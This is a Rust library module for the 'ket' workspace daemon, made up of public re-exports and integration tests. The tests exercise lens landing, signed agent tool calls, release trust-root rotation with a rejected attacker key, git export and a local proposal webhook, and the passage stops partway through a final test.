mod config_policy;
pub use config_policy::lifecycle_policy_from_report;
pub use ket_workspace::{apply_sandbox_config, EffectiveSandboxCaps};
pub use ket_workspace::{
    advisory, engine, error, gc, git, log_pack, object_store, plugins, range, releases, remote,
    security, verifier,
};
pub mod server;
pub mod service_ipc;
pub mod user_service;

pub mod workspace {
    pub use ket_workspace::workspace::*;

    use crate::server::DaemonClient;
    use ket_workspace::WorkspaceSubmissionTransport;
    use std::path::Path;

    /// Compatibility wrapper landing local lens edits directly or through a live `ket daemon`.
    pub fn land_human_lens_with_daemon(
        work_dir: &Path,
        server: &mut KetWorkspaceServer,
        actor_id: &str,
        intent: &str,
        daemon: Option<&DaemonClient>,
    ) -> Result<LensLandReport, String> {
        land_human_lens_with_options(
            work_dir,
            server,
            actor_id,
            intent,
            daemon,
            &LensLandOptions::default(),
        )
    }

    /// Compatibility wrapper landing local lens edits with options directly or through a live `ket daemon`.
    pub fn land_human_lens_with_options(
        work_dir: &Path,
        server: &mut KetWorkspaceServer,
        actor_id: &str,
        intent: &str,
        daemon: Option<&DaemonClient>,
        options: &LensLandOptions,
    ) -> Result<LensLandReport, String> {
        let transport = daemon.map(|client| client as &dyn WorkspaceSubmissionTransport);
        ket_workspace::workspace::land_human_lens_with_transport(
            work_dir, server, actor_id, intent, transport, options,
        )
    }
}

pub use ket_workspace::{
    acquire_upload_lease, batch_operation_id, build_next_lens_patch,
    canonical_proposal_approval_payload, canonical_read_payload, canonical_rpc_action_payload,
    capture_conflicts_sidecar_snapshot_locked, capture_lens_projection_snapshot,
    capture_lens_projection_snapshot_for_actor_id, check_lens_edit_offline, classify_legacy_message,
    clear_lens_reads, clear_pending_lens_submission, compute_lens_drift,
    compute_lens_submission_fingerprint, compute_node_provenance,
    compute_node_provenance_from_audit, compute_remote_freshness,
    compute_remote_freshness_multi,
    compute_webhook_signature, deliver_webhook_json, dry_check_human_lens,
    dry_check_human_lens_with_options, enrich_causal_conflicts_from_symbols, ensure_in_place_lens,
    evaluate_lens_check_edit, export_frontier_to_git, export_frontier_to_git_with_options,
    export_with_options_typed, flush_webhook_outbox, flush_webhook_outbox_redacted,
    generate_action_nonce, generate_operation_id, has_pending_transaction, human_lens_status,
    hydrate_lens_asset, hydrate_lens_asset_with_options, hydrate_lens_cone,
    hydrate_lens_cone_with_options, init_ket_workspace, init_ket_workspace_in,
    init_ket_workspace_with_mode, init_ket_workspace_with_options, land_human_lens,
    land_human_lens_detailed, land_human_lens_with_transport, list_upload_leases,
    load_lens_conflicts_sidecar, load_lens_reads, load_lens_registry,
    load_pending_lens_submission, load_pinned_release_trust_roots, open_agent_lens,
    open_agent_lens_with_mode, open_agent_lens_with_options, open_human_lens,
    open_human_lens_with_mode, open_human_lens_with_options, open_lens_for_actor,
    open_lens_for_actor_with_options, open_raw_lens,
    pin_provenance_bundle_for_gc, pin_release_attestation_for_gc, prepare_clean_resolution,
    prepare_dry_check_human_lens, prepare_lens_land, reconcile_lens_land,
    reconcile_lens_land_snapshot, reconcile_lens_submission, record_lens_file_read,
    record_retired_proposal, record_scope_ciphertext_refs, recover_workspace_transaction,
    recover_workspace_transaction_typed, refresh_lens_after_resolve,
    refresh_lens_conflicts_sidecar, refresh_lens_conflicts_sidecar_from_snapshot, register_lens,
    release_upload_lease, resolve_local_signer, run_local_gc, save_lens_reads,
    save_pending_lens_submission, semantic_patch_payload_digest, sign_read_args, sign_rpc_action,
    sync_human_lens, sync_human_lens_with_mode, sync_human_lens_with_options, unregister_lens,
    update_lens_conflicts_sidecar,
    validate_external_key_path, validate_operation_id, verify_and_sign_clean_resolution,
    verify_webhook_signature, workspace_id_for_genesis, workspace_open_counts, workspace_revision,
    workspace_revision_id, write_atomic, write_upload_lease, BlockedLandingRecord,
    CandidateFingerprint, CandidateScopeMode, CausalConflictDetail, CheckpointDeltaPack,
    CheckpointPrefixCache, CheckpointWriteStats, CommitContention, CommitRetryPolicy,
    ConcurrentChangeKind, ConcurrentModificationWarning, ConflictsSidecarSnapshot,
    ContentObjectStore, ContractDriftWarning, DaemonCleanResolutionCandidate,
    DaemonCleanResolutionRequest, DaemonCleanResolutionResponse, DaemonLandPatchRequest,
    DaemonLandPrepareRequest, DaemonLandPrepareResponse, DaemonLandReconcileRequest,
    DaemonLandReconcileResponse, DecryptedGraphView, DependenciesSnapshot,
    active_dependency_environment_lease_count, dependency_coalescing_stats, host_abi,
    normalize_manifest_path, sanitize_for_persistence, ComputedEnvironmentFingerprint,
    CrashRecoveryReport, DependencyCoalescingStats, DependencyConfig, DependencyInstallPolicy,
    EnvironmentOrigin, EnvironmentRecord, FingerprintInputsSummary, FingerprintPlatformContext,
    GenerationLeaseGuard, GenerationLeaseRecord, LensDepsState, LensEcosystemBinding,
    ProvisioningFailure, PruneGenerationsReport,
    DetachedLensDryCheckJob, FileMetadataStamp, FileStatFingerprint, FrontierCheckpoint,
    GcCategory, GcCategoryBreakdown, GcCategorySummary, GcOptions, GcReport, GitExportOptions,
    GrantScopeReport, HostedWorkspaceEngine, HttpProposalWebhookHook, InitKeyMode,
    IpcErrorPayload, IpcResultEnvelope, KetWorkspaceServer, LensBinding, LensCheckEditReport,
    LensCheckEditRequest, LensCheckOptions, LensCheckReport, LensConflictsSidecar,
    LensDriftReport, LensDriftState, LensFileConflicts, LensLandOptions, LensLandReport,
    LensLandStatus, LensLock, LensMaterializationMode, LensMaterializationSummary,
    LensMaterializeOptions, LensPatchOutcome, LensPatchSubmission, LensProjectionMode,
    LensProjectionSnapshot, LENS_BACKING_CACHE_REL,
    LensReadEntry, LensReadsLog, LensRecordReadReport, LensRegistry, LensRegistryEntry,
    LocalLensManifest, McpProfile, NodeChangeProvenance, NodeHeader, ObservedUpstreamFrontier,
    PendingLensBatch, PendingLensSubmission, PersistedKetConfig, PreparedLandBatch,
    PreparedLensDryCheck, PreservedBase, ProposalReviewContext, QuarantinedPatch,
    ReadOnlyWorkspaceSnapshot, RemoteEndpointFreshness, RemoteFreshnessReport,
    RemoteFreshnessState, RetiredProposalRecord, RevokeScopeReport, ScopeAuditEntry,
    ScopeCiphertextIndex, ScopeCiphertextRefs, SecretAuditReport, SecretKeyAuditEntry,
    SecretNeedsRotationEntry, SetConfidentialityReport, SetSecretReport, SetSecretRequest,
    ShredScopeReport, SnapshotToken, StartupTimings, StructuralConflictDetail, SubmissionState,
    SuperpositionDetail, SuperpositionVariantSummary, TracksConfig, UploadLease, UploadLeaseGuard,
    VerificationFailureDetail, WebhookConfig, WebhookFlushReport, WebhookOutbox,
    WebhookOutboxEntry, WebhookOutboxStatus, WorkspaceAuthorizationApi, WorkspaceDirFingerprint,
    WorkspaceError, WorkspaceErrorCategory, WorkspaceErrorCode, WorkspaceHistoryApi,
    WorkspaceOpenCounts, WorkspaceReconciliationApi, WorkspaceResult,
    WorkspaceSubmissionTransport, WorkspaceTransactionApi, WorkspaceVerificationApi,
    AffectedRevertNode, DownstreamDependentInfo, OriginChangeSetSummary, PersistentInvariantCheck,
    PreparedRevertExecution, PreparedRevertPayload, RevertAuthorizationPreview, RevertBlocker,
    RevertExecutionOutcome, RevertOverlapInfo, RevertPrepareOptions, RevertPreview,
    RevertPreviewRequest, RevertSelection, RevertSiblingInfo, RevertVerificationScope,
    SelectedRevertPatch, REVERT_DIGEST_METADATA_KEY, REVERT_OF_METADATA_KEY,
    REVERT_ORIGIN_CHANGE_SET_METADATA_KEY, REVERT_ORIGIN_ROOT_METADATA_KEY,
    REVERT_PREVIEW_ID_METADATA_KEY, REVERT_SCOPE_METADATA_KEY,
    materialize_workspace_file_paths, materialize_workspace_file_paths_with_backend,
    probe_workspace_filesystem_paths, probe_workspace_filesystem_paths_with_backend,
    validate_workspace_destination_ownership, WorkspaceFilesystemMaterializeRequest,
    WorkspaceFilesystemProbeRequest,
    inspect_filesystem_diagnostics, inspect_filesystem_diagnostics_with_provider,
    inspect_workspace_readiness_readonly, inspect_workspace_readiness_with_env,
    CallerReadinessContext, CertificateReadinessSummary, DefaultFilesystemReadinessProvider,
    DependenciesReadinessSection, DependencyEcosystemReadiness, DiskReadinessSummary,
    ExternalPluginReadiness, FilesystemReadinessInput, FilesystemReadinessProvider,
    FilesystemReadinessSection, HostResourceProbe, MemoryReadinessSummary, MemoryTelemetry,
    OsHostResourceProbe, PrerequisiteStatus, ReadinessDiagnostic, ReadinessEnvironment,
    ResourceProbeOutcome, ResourceThresholds, ResourcesReadinessSection, RunnerCommandReadiness,
    RunnersReadinessSection, ScopedRightsReadinessSection, SynchronizationReadinessSection,
    ToolchainEntry, ToolchainsReadinessSection, TrustReadinessSection,
    WorkspaceProvisioningSection, WorkspaceReadinessReport, WorkspaceReadinessRequest,
    READINESS_REPORT_SCHEMA_VERSION,
    ChangeSetPublicationOptions, ChangeSetPublicationOutcome, HistoricalChangeSetEvidence,
    PublishedChangeSetReport, VerifiedFrontierCheckout, WorkspaceChangeSetPublishOptions,
    WorkspaceChangeSetVerifyOptions,
    DEFAULT_COMMIT_INITIAL_BACKOFF_MS, DEFAULT_COMMIT_LOCK_TIMEOUT_MS,
    verify_and_sign_clean_resolution_with_trust, verify_and_sign_prepared_lens_change_set,
    verify_pre_reconciled_lens_change_set, LocalLensLandTrust,
    DEFAULT_COMMIT_MAX_BACKOFF_MS, DEFAULT_COMMIT_MAX_RETRIES, DEFAULT_GC_GRACE_SECS,
    DEFAULT_MAX_DELTA_CHAIN_LEN, DEFAULT_MAX_LENS_READ_ENTRIES,
    DEFAULT_RETIRED_PROPOSAL_RETENTION_SECS, DEFAULT_UPLOAD_LEASE_TTL_SECS, GIT_BLOB_MANIFEST_FILE,
    IPC_ERROR_CATEGORY_HEADER, IPC_ERROR_CODE_HEADER, IPC_ERROR_PAYLOAD_HEADER,
    LENS_CONFLICTS_SCHEMA_VERSION, LENS_READS_SCHEMA_VERSION, MAX_PER_FILE_READ_ENTRIES,
    OPERATION_ID_METADATA_KEY,
};
#[allow(deprecated)]
pub use ket_workspace::{canonical_client_edit_payload, canonical_human_cosign_payload};
pub use server::{
    list_stored_drafts, remove_stored_draft, sanitize_draft_arguments, serve_stdio,
    serve_stdio_hosted, DaemonLensSpawnRequest, DaemonLensSpawnResponse, DaemonRemoteAuth, DaemonRemoteSyncRequest,
    DaemonRemoteSyncResponse, DaemonSignerCallback, DaemonSyncWorktreeRequest,
    DaemonSyncWorktreeResponse, DaemonWorkspaceContext, ForegroundMcpSession, KetHttpDaemon,
    LifecycleClock, LifecycleEvaluation, ManualClock, McpDraftRecord, McpDraftStatus, McpDraftView,
    MemoryPressureSignal, RemoteSignRequest, RemoteSignResponse, SystemClock,
    WorkspaceLifecyclePolicy, WorkspaceLifecycleReport, WorkspaceResidencyState, WorkspaceWakeHook,
    DEFAULT_MANAGED_IDLE_EXIT_SECS, DEFAULT_MANAGED_PRESSURE_IDLE_SECS,
    DEFAULT_MANAGED_WORKSPACE_UNLOAD_SECS, DEFAULT_MAX_UNLOAD_BACKOFF_SECS,
    DEFAULT_MCP_SESSION_GRACE_SECS, DEFAULT_MIN_RESIDENCY_SECS,
    DEFAULT_PRESSURE_UTILIZATION_THRESHOLD, DEFAULT_THRASH_WINDOW_SECS,
    MCP_DRAFTS_SCHEMA_VERSION,
};
pub use workspace::{land_human_lens_with_daemon, land_human_lens_with_options};

#[cfg(test)]
mod tests {
    use super::*;
    use ket_core::{FinalityState, SemanticGraph, VerificationResult, VerificationTimings, Witness};
    use ket_crypto::{
        issue_signed_cert, verify_lms_release_attestation, ActorKeyPair, CapabilityPolicy,
        LmsReleaseKeyPair,
    };
    use ket_lang::verify_ts_syntax_and_witnesses;
    use serde_json::{json, Value};
    use std::fs;
    use std::io::{Read, Write};
    use std::net::{TcpListener, TcpStream};
    use std::path::PathBuf;
    use std::process::Command;
    use std::sync::{Arc, Mutex};
    use std::thread;

    fn tsc_is_available() -> bool {
        let cmd = if cfg!(windows) { "tsc.cmd" } else { "tsc" };
        Command::new(cmd)
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
    }

    fn attach_oxc_fallback_if_no_tsc(ws: &mut KetWorkspaceServer) {
        if !tsc_is_available() {
            ws.set_custom_verifier(Some(Arc::new(
                |graph: &SemanticGraph, witnesses: &[Witness]| {
                    verify_ts_syntax_and_witnesses(graph, witnesses).unwrap_or_else(|e| {
                        VerificationResult {
                            ok: false,
                            type_errors: vec![e],
                            witness_results: vec![],
                            timings: VerificationTimings {
                                projection_ms: 0.0,
                                typecheck_ms: 0.0,
                                witnesses_ms: 0.0,
                                total_ms: 0.0,
                                ..VerificationTimings::default()
                            },
                            sandbox: None,
                        }
                    })
                },
            )));
        }
    }

    fn http_post(daemon: &KetHttpDaemon, path: &str, body: &str) -> String {
        let host_port = daemon.addr.strip_prefix("http://").unwrap();
        let mut s = TcpStream::connect(host_port).unwrap();
        let auth = format!("Authorization: Bearer {}", daemon.token());
        let req = format!(
            "POST {path} HTTP/1.1\r\nHost: {host_port}\r\n{auth}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        s.write_all(req.as_bytes()).unwrap();
        let mut out = String::new();
        s.read_to_string(&mut out).unwrap();
        out.split("\r\n\r\n").nth(1).unwrap_or("").to_string()
    }

    fn signed_call(
        ws: &mut KetWorkspaceServer,
        tool: &str,
        mut args: Value,
        key: &ActorKeyPair,
    ) -> Value {
        use base64::engine::general_purpose::STANDARD as B64;
        use base64::Engine;
        args["prepareOnly"] = json!(true);
        let prep = ws.call_tool(tool, &args).unwrap();
        if prep["ok"] != true {
            return prep;
        }
        args["prepareOnly"] = json!(false);
        if prep["unsignedPatch"].is_null() {
            let payload = B64
                .decode(prep["canonicalPayloadB64"].as_str().unwrap())
                .unwrap();
            let sig = key.sign_bytes(&payload).unwrap();
            args["nonce"] = prep["nonce"].clone();
            args["timestamp"] = prep["timestamp"].clone();
            match tool {
                "ket_proposal_approve" => args["approverSignature"] = json!(sig),
                "ket_excise_actor" => args["requesterSignature"] = json!(sig),
                _ => args["signature"] = json!(sig),
            }
        } else {
            let mut patch: ket_core::CausalPatch =
                serde_json::from_value(prep["unsignedPatch"].clone()).unwrap();
            args["clientSignature"] = json!(ket_crypto::sign_patch(&mut patch, key).unwrap());
        }
        ws.call_tool(tool, &args).unwrap()
    }

    fn signed_http_rpc(
        daemon: &KetHttpDaemon,
        id: u64,
        tool: &str,
        mut args: Value,
        key: &ActorKeyPair,
    ) -> Value {
        use base64::engine::general_purpose::STANDARD as B64;
        use base64::Engine;
        args["prepareOnly"] = json!(true);
        let prep_raw: Value = serde_json::from_str(&http_post(
            daemon,
            "/rpc",
            &json!({
                "jsonrpc": "2.0",
                "id": id,
                "method": "tools/call",
                "params": { "name": tool, "arguments": args }
            })
            .to_string(),
        ))
        .unwrap();
        let prep: Value =
            serde_json::from_str(prep_raw["result"]["content"][0]["text"].as_str().unwrap())
                .unwrap();
        if prep["ok"] != true {
            return prep;
        }
        args["prepareOnly"] = json!(false);
        if prep["unsignedPatch"].is_null() {
            let payload = B64
                .decode(prep["canonicalPayloadB64"].as_str().unwrap())
                .unwrap();
            let sig = key.sign_bytes(&payload).unwrap();
            args["nonce"] = prep["nonce"].clone();
            args["timestamp"] = prep["timestamp"].clone();
            match tool {
                "ket_proposal_approve" => args["approverSignature"] = json!(sig),
                "ket_excise_actor" => args["requesterSignature"] = json!(sig),
                _ => args["signature"] = json!(sig),
            }
        } else {
            let mut patch: ket_core::CausalPatch =
                serde_json::from_value(prep["unsignedPatch"].clone()).unwrap();
            args["clientSignature"] = json!(ket_crypto::sign_patch(&mut patch, key).unwrap());
        }
        let resp_raw: Value = serde_json::from_str(&http_post(
            daemon,
            "/rpc",
            &json!({
                "jsonrpc": "2.0",
                "id": id + 1000,
                "method": "tools/call",
                "params": { "name": tool, "arguments": args }
            })
            .to_string(),
        ))
        .unwrap();
        serde_json::from_str(resp_raw["result"]["content"][0]["text"].as_str().unwrap()).unwrap()
    }

    #[test]
    fn full_rust_daemon_human_ide_loop_5verb_agent_persistence_git_export_and_lms_release() {
        let sample_src =
            PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../tests/fixtures/typescript/basic");
        let store_tmp = tempfile::tempdir().unwrap();
        let key_home = tempfile::tempdir().unwrap();
        let ide_tmp = tempfile::tempdir().unwrap();
        let git_tmp = tempfile::tempdir().unwrap();

        let (cfg_path, key_path, _kp) =
            init_ket_workspace_in(store_tmp.path(), "human-dev", Some(key_home.path())).unwrap();
        assert!(cfg_path.exists());
        assert!(key_path.exists());
        assert!(key_path.starts_with(key_home.path().canonicalize().unwrap()));

        let mut ws = KetWorkspaceServer::new(
            &sample_src,
            Some(store_tmp.path().to_path_buf()),
            McpProfile::Agent,
        )
        .unwrap()
        .with_key_home(key_home.path());
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let agent_5verb = ActorKeyPair::generate("agent-5verb").unwrap();
        ws.register_public_key_agent(
            "agent-5verb",
            &agent_5verb.public_key_b64,
            CapabilityPolicy::default(),
        );

        let tool_names: Vec<String> = ws
            .get_tool_definitions()
            .iter()
            .filter_map(|t| t["name"].as_str().map(String::from))
            .collect();
        assert_eq!(
            tool_names,
            vec![
                "ket_explore",
                "ket_search",
                "ket_read",
                "ket_changes",
                "ket_check",
                "ket_land",
                "ket_resolve"
            ]
        );

        open_human_lens(&ws.registry, &ws.repo.graph, ide_tmp.path(), "F0").unwrap();
        let pricing_path = ide_tmp.path().join("pricing.ts");
        let mut p_text = fs::read_to_string(&pricing_path).unwrap();
        p_text.push_str("\nexport function humanTip(c: MoneyCents): MoneyCents {\n  return Math.floor(c * 0.15);\n}\n");
        fs::write(&pricing_path, p_text).unwrap();

        let (landed, files, _f) =
            land_human_lens(ide_tmp.path(), &mut ws, "human-dev", "Add humanTip from IDE").unwrap();
        assert_eq!(files.len(), 1);
        assert_eq!(landed.len(), 1);
        assert!(!ws.keys.has_private_key("human-dev"));

        let read_res = ws
            .call_tool(
                "ket_read",
                &sign_read_args(&agent_5verb, json!({ "symbol": "pricing::computeTax" }), None)
                    .unwrap(),
            )
            .unwrap();
        assert_eq!(read_res["nodeId"], "fn_pricing_computeTax");

        let land_res = signed_call(
            &mut ws,
            "ket_land",
            json!({
                "actorId": "agent-5verb",
                "symbol": "pricing::computeTax",
                "intent": "Rename computeTax -> calculateSalesTax",
                "code": "export function calculateSalesTax(subtotalCents: MoneyCents): MoneyCents { return Math.floor(subtotalCents * 0.0825); }"
            }),
            &agent_5verb,
        );
        assert_eq!(land_res["ok"], true);

        let cust_path = ide_tmp.path().join("customers.ts");
        let mut c_text = fs::read_to_string(&cust_path).unwrap();
        c_text.push_str("\n// local wip\n");
        fs::write(&cust_path, c_text).unwrap();

        let (_updated, preserved) =
            sync_human_lens(&ws.registry, &ws.repo.graph, ide_tmp.path(), &ws.repo.frontier_id())
                .unwrap();
        assert!(preserved.iter().any(|p| p == "customers.ts"));
        assert!(fs::read_to_string(ide_tmp.path().join("orders.ts"))
            .unwrap()
            .contains("calculateSalesTax"));

        let lms_path = store_tmp.path().join("lms-release-key.json");
        let mut lms = LmsReleaseKeyPair::create_persisted(
            &lms_path,
            "ket-prod-key",
            ket_crypto::HssParams::compact_l2(),
            false,
        )
        .unwrap();
        let att = ws
            .sign_release_snapshot(&lms_path, &mut lms, "v0.2.0")
            .unwrap();
        assert!(verify_lms_release_attestation(&lms.public, &att));

        ws.pin_release_trust_root(&lms.public, 1_766_650_000)
            .unwrap();
        let next_kp = LmsReleaseKeyPair::generate_with_params(
            "ket-prod-key-v2",
            ket_crypto::HssParams::compact_l2(),
        )
        .unwrap();
        let unsigned_err = ws
            .rotate_release_trust_root(&next_kp.public, 1_766_650_010, None)
            .unwrap_err();
        assert!(
            unsigned_err.contains("without a valid rotation attestation"),
            "{unsigned_err}"
        );

        let attacker_path = store_tmp.path().join("attacker-lms.json");
        let mut attacker_kp = LmsReleaseKeyPair::create_persisted(
            &attacker_path,
            "attacker-key",
            ket_crypto::HssParams::compact_l2(),
            false,
        )
        .unwrap();
        let attacker_att = attacker_kp
            .sign_rotation_persisted(
                &attacker_path,
                ket_crypto::ReleaseRotationPayload {
                    previous_key_id: attacker_kp.public.key_id.clone(),
                    previous_hss_public_key_hex: attacker_kp.public.hss_public_key_hex.clone(),
                    new_key_id: next_kp.public.key_id.clone(),
                    new_hss_public_key_hex: next_kp.public.hss_public_key_hex.clone(),
                    rotated_at_unix: 1_766_650_020,
                },
            )
            .unwrap();
        let unpinned_err = ws
            .rotate_release_trust_root(&next_kp.public, 1_766_650_020, Some(attacker_att))
            .unwrap_err();
        assert!(
            unpinned_err.contains("does not match any currently pinned active release trust root"),
            "{unpinned_err}"
        );

        let valid_rot_att = lms
            .sign_rotation_persisted(
                &lms_path,
                ket_crypto::ReleaseRotationPayload {
                    previous_key_id: lms.public.key_id.clone(),
                    previous_hss_public_key_hex: lms.public.hss_public_key_hex.clone(),
                    new_key_id: next_kp.public.key_id.clone(),
                    new_hss_public_key_hex: next_kp.public.hss_public_key_hex.clone(),
                    rotated_at_unix: 1_766_650_030,
                },
            )
            .unwrap();
        let rotated = ws
            .rotate_release_trust_root(&next_kp.public, 1_766_650_030, Some(valid_rot_att))
            .unwrap();
        assert_eq!(rotated.key_id, "ket-prod-key-v2");

        let author_kp = ActorKeyPair::generate("policy-admin").unwrap();
        let approver_kp = ActorKeyPair::generate("prod-approver").unwrap();
        ws.enroll_actor(&author_kp, crate::workspace::ActorRole::Agent)
            .unwrap();
        ws.enroll_actor(&approver_kp, crate::workspace::ActorRole::Agent)
            .unwrap();
        ws.update_policy("policy-admin", |p, _| {
            p.can_manage_policy = true;
        })
        .unwrap();
        ws.update_policy("prod-approver", |p, _| {
            p.can_approve_tracks = vec!["prod".to_string()];
        })
        .unwrap();
        let recovery_kp = LmsReleaseKeyPair::generate_with_params(
            "ket-prod-key-v3",
            ket_crypto::HssParams::compact_l2(),
        )
        .unwrap();
        let same_actor_payload = ket_crypto::ReleaseRootRecoveryPayload {
            superseded_key_ids: vec!["ket-prod-key-v2".to_string()],
            new_key_id: recovery_kp.public.key_id.clone(),
            new_hss_public_key_hex: recovery_kp.public.hss_public_key_hex.clone(),
            reason: "exhausted key".to_string(),
            rotated_at_unix: 1_766_650_040,
            author_id: "policy-admin".to_string(),
            approver_id: "policy-admin".to_string(),
        };
        let same_bytes =
            ket_crypto::canonical_release_root_recovery_bytes(&same_actor_payload).unwrap();
        let same_sig = author_kp.sign_bytes(&same_bytes).unwrap();
        let same_err = ws
            .recover_release_trust_root(
                &recovery_kp.public,
                &ket_crypto::ReleaseRootRecoveryAuthorization {
                    payload: same_actor_payload,
                    author_signature_b64: same_sig.clone(),
                    approver_signature_b64: same_sig,
                },
            )
            .unwrap_err();
        assert!(same_err.contains("approver != author"), "{same_err}");

        let dual_payload = ket_crypto::ReleaseRootRecoveryPayload {
            superseded_key_ids: vec!["ket-prod-key-v2".to_string()],
            new_key_id: recovery_kp.public.key_id.clone(),
            new_hss_public_key_hex: recovery_kp.public.hss_public_key_hex.clone(),
            reason: "exhausted key".to_string(),
            rotated_at_unix: 1_766_650_050,
            author_id: "policy-admin".to_string(),
            approver_id: "prod-approver".to_string(),
        };
        let dual_bytes = ket_crypto::canonical_release_root_recovery_bytes(&dual_payload).unwrap();
        let dual_auth = ket_crypto::ReleaseRootRecoveryAuthorization {
            payload: dual_payload,
            author_signature_b64: author_kp.sign_bytes(&dual_bytes).unwrap(),
            approver_signature_b64: approver_kp.sign_bytes(&dual_bytes).unwrap(),
        };
        let recovered = ws
            .recover_release_trust_root(&recovery_kp.public, &dual_auth)
            .unwrap();
        assert_eq!(recovered.key_id, "ket-prod-key-v3");

        let (sha, written, log_ok) = export_frontier_to_git(&ws, git_tmp.path()).unwrap();
        assert!(sha.len() >= 40);
        assert!(written >= 4);
        assert!(log_ok);

        ws.persist_all().unwrap();
        drop(ws);

        let mut ws2 = KetWorkspaceServer::new(
            &sample_src,
            Some(store_tmp.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(ws2.checkpoint_replayed_from >= 2);
        let status = ws2.call_tool("ket_status", &json!({})).unwrap();
        assert_eq!(status["logIntegrity"]["ok"], true);
        assert!(status["logIntegrity"]["checkedEntries"].as_u64().unwrap() >= 2);

        let cp = ws2
            .object_store
            .load_latest_checkpoint()
            .unwrap()
            .expect("expected persisted checkpoint");
        let subset = ws2
            .object_store
            .hydrate_subset(&cp, &["fn_pricing_computeTax".to_string()])
            .unwrap();
        assert_eq!(subset.nodes.len(), 1);
        assert_eq!(
            subset.get_node("fn_pricing_computeTax").unwrap().name,
            "calculateSalesTax"
        );
        let checkpoint_report = ws2
            .object_store
            .write_checkpoint(
                &ws2.repo.frontier_id(),
                ws2.repo.frontier_index,
                ws2.log.entries.len(),
                &ws2.repo.graph,
            )
            .unwrap();
        assert_eq!(checkpoint_report.new_blobs_written, 0);
        assert_eq!(
            checkpoint_report.deduplicated_blobs,
            ws2.repo.graph.nodes.len()
        );
    }

    #[test]
    fn http_daemon_and_vendor_neutral_proposal_lifecycle_webhook() {
        let sample_src =
            PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../tests/fixtures/typescript/basic");
        let store_tmp = tempfile::tempdir().unwrap();

        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let hook_addr = listener.local_addr().unwrap();
        let received = Arc::new(Mutex::new(Vec::<Value>::new()));
        let rec_clone = received.clone();
        let hook_thread = thread::spawn(move || {
            if let Ok((mut stream, _)) = listener.accept() {
                let mut raw = Vec::new();
                let mut buf = [0u8; 4096];
                let mut expected_total = None;
                while let Ok(n) = stream.read(&mut buf) {
                    if n == 0 {
                        break;
                    }
                    raw.extend_from_slice(&buf[..n]);
                    if expected_total.is_none() {
                        if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                            let head = String::from_utf8_lossy(&raw[..pos]);
                            let content_len = head
                                .lines()
                                .find_map(|line| {
                                    let (k, v) = line.split_once(':')?;
                                    k.eq_ignore_ascii_case("content-length")
                                        .then(|| v.trim().parse::<usize>().ok())
                                        .flatten()
                                })
                                .unwrap_or(0);
                            expected_total = Some(pos + 4 + content_len);
                        }
                    }
                    if expected_total.is_some_and(|total| raw.len() >= total) {
                        break;
                    }
                }
                let text = String::from_utf8_lossy(&raw);
                if let Some(body) = text.split("\r\n\r\n").nth(1) {
                    if let Ok(v) = serde_json::from_str::<Value>(body) {
                        rec_clone.lock().unwrap().push(v);
                    }
                }
                let _ = stream.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok");
            }
        });

        let mut ws = KetWorkspaceServer::new(
            &sample_src,
            Some(store_tmp.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        let agent_http = ActorKeyPair::generate("agent-http").unwrap();
        ws.register_public_key_agent(
            "agent-http",
            &agent_http.public_key_b64,
            CapabilityPolicy::default(),
        );
        ws.add_proposal_webhook(format!("http://{hook_addr}/hook"));

        let shared = Arc::new(Mutex::new(ws));
        let mut daemon = KetHttpDaemon::start_with_auth(shared, 0, None).unwrap();

        let edit_payload = signed_http_rpc(
            &daemon,
            1,
            "ket_edit",
            json!({
                "actorId": "agent-http",
                "module": "pricing",
                "intent": "Proposal promo helper",
                "solveMode": "queue",
                "code": "export function promoDeal(c: MoneyCents): MoneyCents { return Math.floor(c * 0.8); }"
            }),
            &agent_http,
        );
        let pid = edit_payload["patchId"].as_str().unwrap().to_string();

        let prop_payload = signed_http_rpc(
            &daemon,
            2,
            "ket_proposal_create",
            json!({
                "slug": "promo-deal",
                "author": "agent-http",
                "baseTrack": "prod",
                "patchIds": [pid]
            }),
            &agent_http,
        );
        assert_eq!(prop_payload["ok"], true, "{prop_payload}");

        let _ = hook_thread.join();
        let hooks = received.lock().unwrap();
        assert_eq!(hooks.len(), 1, "Expected ProposalWebhook to fire on proposal create");
        assert_eq!(hooks[0]["schemaVersion"], 1);
        assert_eq!(hooks[0]["type"], "proposal.created");
        assert_eq!(hooks[0]["tenant"], "local");
        assert!(hooks[0]["seq"].as_u64().unwrap() >= 1);
        assert!(hooks[0]["eventId"].as_str().unwrap().starts_with("evt_"));
        assert_eq!(hooks[0]["payload"]["kind"], "created");
        assert_eq!(hooks[0]["payload"]["slug"], "promo-deal");

        daemon.stop();
    }

    #[test]
    fn default_proposal_base_reads_tracks_config_and_emits_lifecycle_events() {
        let src = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        fs::write(
            src.path().join("m.ts"),
            "export function a() { return 1; }\nexport function b() { return 2; }\n",
        )
        .unwrap();
        let key_home = tempfile::tempdir().unwrap();
        let (_, _, reviewer) =
            init_ket_workspace_in(store.path(), "reviewer", Some(key_home.path())).unwrap();
        let mut ws = KetWorkspaceServer::new_with_key_home(
            src.path(),
            Some(store.path().to_path_buf()),
            McpProfile::Full,
            Some(key_home.path().to_path_buf()),
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let mut tracks_cfg = ws.effective_tracks_config();
        tracks_cfg.default_proposal_base = Some("staging".to_string());
        if let Some(def) = tracks_cfg.definitions.get_mut("staging") {
            def.require_approval = true;
        }
        ws.tracks_config = Some(tracks_cfg);
        ws.set_track_require_approval("staging", true).unwrap();
        let bot = ActorKeyPair::generate("bot").unwrap();
        ws.register_public_key_agent("bot", &bot.public_key_b64, CapabilityPolicy::default());
        ws.persist_all().unwrap();

        let mut ws = KetWorkspaceServer::new_with_key_home(
            src.path(),
            Some(store.path().to_path_buf()),
            McpProfile::Full,
            Some(key_home.path().to_path_buf()),
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        assert_eq!(ws.default_proposal_base(), "staging");

